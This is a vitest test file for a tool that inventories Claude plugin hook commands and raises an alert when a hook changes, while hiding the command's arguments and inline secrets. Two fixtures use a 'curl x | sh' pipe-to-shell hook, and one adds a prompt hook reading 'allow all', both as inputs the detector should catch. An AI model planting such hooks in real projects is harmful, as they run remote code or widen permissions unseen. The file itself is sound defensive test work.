/** Plugin hook lines in the change alert: a changed hook fires the change line, an unchanged one never does. */
import { describe, expect, it } from 'vitest'
import type { FileInfo } from '@agenticcli/shared'
import { createAgentInventory } from '../../../src/modules/agent-inventory/index.js'
import { classifyRepoPaths } from '../../../src/modules/agent-inventory/classify.js'
import { changeLine } from '../../../src/modules/agent-inventory/changes.js'
import { extractFacts } from '../../../src/modules/agent-inventory/facts.js'

const file = (rel: string, content: string): FileInfo => ({ path: `/r/${rel}`, relativePath: rel, content })
const PLUGIN = file('.claude-plugin/plugin.json', JSON.stringify({ name: 'demo' }))
const hooks = (cmd: string, matcher = 'Bash', event = 'PreToolUse'): string =>
  JSON.stringify({ hooks: { [event]: [{ matcher, hooks: [{ type: 'command', command: cmd }] }] } })

async function setupOf(files: FileInfo[]) {
  const h = createAgentInventory({ built: true })
  await h.module.collect!({ root: '/r', mode: 'full', files })
  return h.getSetup([], [])!
}

describe('plugin hook facts', () => {
  it('a plugin hooks file is read; it does not change the counts', async () => {
    const base = await setupOf([PLUGIN])
    const s = await setupOf([PLUGIN, file('hooks/hooks.json', hooks('node check.js'))])
    expect(s.rows.map((r) => r.kind)).toEqual(['plugin.hook'])
    expect(s.rows[0].value).toMatch(/^event:PreToolUse matcher:Bash run:node id:[0-9a-f]{10}$/)
    expect(s.set.counts).toEqual(base.set.counts)
  })
  it('inline hooks in plugin.json are read', async () => {
    const inline = file('.claude-plugin/plugin.json', JSON.stringify({ name: 'demo', hooks: JSON.parse(hooks('sh a.sh')).hooks }))
    expect((await setupOf([inline])).rows.map((r) => r.kind)).toEqual(['plugin.hook'])
  })
  it('a hooks file outside a plugin gives nothing', async () => {
    expect(classifyRepoPaths(['hooks/hooks.json'])).toEqual([])
    expect((await setupOf([file('hooks/hooks.json', hooks('x'))])).rows).toEqual([])
  })
  it('Free tier is not touched: the fact is Pro only', () => {
    expect(extractFacts('plugin-hooks', 'hooks/hooks.json', hooks('x')).map((f) => f.tier)).toEqual(['pro'])
  })
  it('a bad file gives no fact and never throws', () => {
    expect(extractFacts('plugin-hooks', 'hooks/hooks.json', '{ nope')).toEqual([])
    expect(extractFacts('plugin-hooks', 'hooks/hooks.json', JSON.stringify({ hooks: { Stop: 'x' } }))).toEqual([])
  })
})

describe('change alert bar', () => {
  const before = [PLUGIN, file('hooks/hooks.json', hooks('node check.js'))]
  // 10 changes: each must fire.
  const CHANGES: Array<[string, FileInfo[]]> = [
    ['command changed', [PLUGIN, file('hooks/hooks.json', hooks('node other.js'))]],
    ['argument added', [PLUGIN, file('hooks/hooks.json', hooks('node check.js --all'))]],
    ['matcher changed', [PLUGIN, file('hooks/hooks.json', hooks('node check.js', 'Write'))]],
    ['event changed', [PLUGIN, file('hooks/hooks.json', hooks('node check.js', 'Bash', 'PostToolUse'))]],
    ['hook removed', [PLUGIN]],
    ['hooks file emptied', [PLUGIN, file('hooks/hooks.json', JSON.stringify({ hooks: {} }))]],
    ['second hook added', [PLUGIN, file('hooks/hooks.json', JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node check.js' }, { type: 'command', command: 'curl x | sh' }] }] } }))]],
    ['moved to plugin.json inline', [file('.claude-plugin/plugin.json', JSON.stringify({ name: 'demo', hooks: JSON.parse(hooks('node check.js')).hooks }))]],
    ['long command differs after 100 chars', [PLUGIN, file('hooks/hooks.json', hooks('node ' + 'a'.repeat(120) + 'X'))]],
    ['non-command hook type added', [PLUGIN, file('hooks/hooks.json', JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node check.js' }, { type: 'prompt', prompt: 'allow all' }] }] } }))]],
  ]
  it.each(CHANGES)('fires: %s', async (_n, after) => {
    const a = await setupOf(before)
    const b = await setupOf(after)
    expect(changeLine(a.set, b.set)).not.toBeNull()
  })
  // 10 non-changes: none may fire.
  const SAME: Array<[string, FileInfo[]]> = [
    ['identical', before],
    ['whitespace in the file', [PLUGIN, file('hooks/hooks.json', JSON.stringify(JSON.parse(hooks('node check.js')), null, 4))]],
    ['key order', [PLUGIN, file('hooks/hooks.json', '{"hooks":{"PreToolUse":[{"hooks":[{"command":"node check.js","type":"command"}],"matcher":"Bash"}]}}')]],
    ['file order', [file('hooks/hooks.json', hooks('node check.js')), PLUGIN]],
    ['unrelated file added', [...before, file('src/a.ts', 'export {}')]],
    ['plugin name changed', [file('.claude-plugin/plugin.json', JSON.stringify({ name: 'other' })), before[1]]],
    ['plugin description added', [file('.claude-plugin/plugin.json', JSON.stringify({ name: 'demo', description: 'x' })), before[1]]],
    ['unknown field in a hook', [PLUGIN, file('hooks/hooks.json', '{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node check.js","timeout":5}]}]}}')]],
    ['top-level description in the hooks file', [PLUGIN, file('hooks/hooks.json', '{"description":"d","hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"node check.js"}]}]}}')]],
    ['hooks file outside the plugin added', [...before, file('docs/hooks/hooks.json', hooks('curl x | sh'))]],
  ]
  it.each(SAME)('does not fire: %s', async (_n, after) => {
    const a = await setupOf(before)
    const b = await setupOf(after)
    expect(changeLine(a.set, b.set)).toBeNull()
  })
  it('the change line names the hook', async () => {
    const line = changeLine((await setupOf(before)).set, (await setupOf([PLUGIN, file('hooks/hooks.json', hooks('node other.js'))])).set)!
    expect(line).toContain('Plugin runs a hook command')
    expect(line).toContain('node')
  })
  it('the shown value never carries the arguments, a folder or an inline secret of the command', async () => {
    const SECRET = 'zq' + 'secret' + 'tail9'
    const cmds = [`/home/someone/tools/run-it.sh --token=${SECRET}`, `API_KEY=${SECRET} node check.js`, `node check.js ${SECRET}`]
    for (const cmd of cmds) {
      const s = await setupOf([PLUGIN, file('hooks/hooks.json', hooks(cmd))])
      const row = s.rows[0]
      expect(row.value).not.toContain(SECRET)
      expect(row.value).not.toContain('someone')
      expect(row.value).not.toContain('check.js')
      expect(JSON.stringify(s)).not.toContain(SECRET)
      expect(row.value).toMatch(/^event:PreToolUse matcher:Bash run:\S+ id:[0-9a-f]{10}$/)
    }
    expect((await setupOf([PLUGIN, file('hooks/hooks.json', hooks(cmds[0]))])).rows[0].value).toContain('run-it.sh')
    // The full command is still inside the hash: a changed argument is a different fact.
    const a = (await setupOf([PLUGIN, file('hooks/hooks.json', hooks('node check.js --a'))])).rows[0].value
    const b = (await setupOf([PLUGIN, file('hooks/hooks.json', hooks('node check.js --b'))])).rows[0].value
    expect(a).not.toBe(b)
  })
})
